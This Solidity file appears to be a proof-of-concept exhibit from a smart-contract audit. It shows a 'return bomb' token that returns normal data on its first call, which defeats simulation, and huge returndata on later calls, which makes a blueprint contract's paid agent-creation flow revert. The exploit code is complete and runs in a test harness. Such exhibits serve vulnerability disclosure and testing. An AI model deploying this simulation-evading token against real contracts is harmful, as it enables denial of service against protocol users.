// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract ConditionalReturnBomb_9110_L10_r1 {
    uint256 public calls;
    uint256 public blobSize;

    constructor(uint256 _blobSize) {
        blobSize = _blobSize;
    }

    fallback() external {
        calls++;
        if (calls == 1) {
            // Normal 32-byte `true` so simulation / gas estimation passes.
            assembly {
                mstore(0, 1)
                return(0, 32)
            }
        } else {
            // Return-bomb: huge zeroed returndata to exhaust the caller's gas.
            assembly {
                return(0, blobSize)
            }
        }
    }
}

contract Exploit_9110_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("admin_action", 1);
        _impact("victim_mistake", 1);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);

        ConditionalReturnBomb_9110_L10_r1 bomb = new ConditionalReturnBomb_9110_L10_r1(5_000_000);

        // Admin enables the malicious token as a payment address with a non-zero cost.
        blueprint.addPaymentAddress(address(bomb));
        blueprint.setCreateAgentTokenCost(address(bomb), 100e18);

        string memory proposal = "base64Proposal";
        string memory url = "https://app.crestal.network";

        // First call: token returns a normal 32-byte true -> flow succeeds (defeats simulation).
        bytes32 pid1 = keccak256("attacker-project-1");
        vm.prank(attacker);
        blueprint.createAgentWithToken(pid1, proposal, address(0), url, address(bomb));
        assertEq(bomb.calls(), 1, "first call should have returned true");

        // Second call: token return-bombs -> paid agent-creation flow reverts.
        bytes32 pid2 = keccak256("attacker-project-2");
        vm.prank(attacker);
        bool reverted;
        try blueprint.createAgentWithToken{gas: 2_000_000}(pid2, proposal, address(0), url, address(bomb)) {
            reverted = false;
        } catch {
            reverted = true;
        }
        assertTrue(reverted, "returnbomb did not cause the paid flow to revert");
    }
}
